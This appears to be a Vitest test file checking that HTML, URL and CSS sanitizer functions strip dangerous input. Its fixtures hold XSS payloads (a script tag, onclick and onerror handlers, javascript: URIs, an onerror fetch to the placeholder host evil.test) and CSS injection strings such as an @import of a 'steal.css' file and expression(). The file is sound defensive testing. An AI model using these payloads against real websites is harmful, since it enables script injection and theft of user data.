import { describe, expect, it } from 'vitest';
import { sanitizeCss, sanitizeHtml, sanitizeUrl } from '../src/utils/sanitizer';

describe('sanitizer', () => {
  it('strips scripts, event handlers, and javascript: URIs from HTML', () => {
    const dirty = `
      <div class="footer" onclick="alert(1)">
        <script>window.hacked = true;</script>
        <img src="x" onerror="fetch('https://evil.test')" />
        <a href="javascript:alert('xss')">Click</a>
        <p>Safe Content</p>
      </div>
    `;

    const clean = sanitizeHtml(dirty);
    expect(clean).not.toContain('<script');
    expect(clean).not.toContain('onclick');
    expect(clean).not.toContain('onerror');
    expect(clean).not.toContain('javascript:');
    expect(clean).toContain('Safe Content');
  });

  it('sanitizes dangerous URLs while allowing safe protocols and data images', () => {
    expect(sanitizeUrl('https://example.com/path')).toBe('https://example.com/path');
    expect(sanitizeUrl('javascript:alert(1)')).toBe('#');
    expect(
      sanitizeUrl('data:text/html,<script>alert(1)</script>', {
        allowDataImage: true,
        fallback: '',
      })
    ).toBe('');
    expect(
      sanitizeUrl('data:image/png;base64,iVBORw0KGgo=', {
        allowDataImage: true,
        fallback: '',
      })
    ).toBe('data:image/png;base64,iVBORw0KGgo=');
  });

  it('strips unsafe directives from CSS', () => {
    const dirtyCss = `
      @import url('https://evil.test/steal.css');
      body { background: #fff; behavior: url(xss.htc); }
      .bad { width: expression(alert(1)); }
    `;
    const cleanCss = sanitizeCss(dirtyCss);
    expect(cleanCss).not.toContain('@import');
    expect(cleanCss).not.toContain('behavior:');
    expect(cleanCss).not.toContain('expression(');
    expect(cleanCss).toContain('background: #fff;');
  });
});
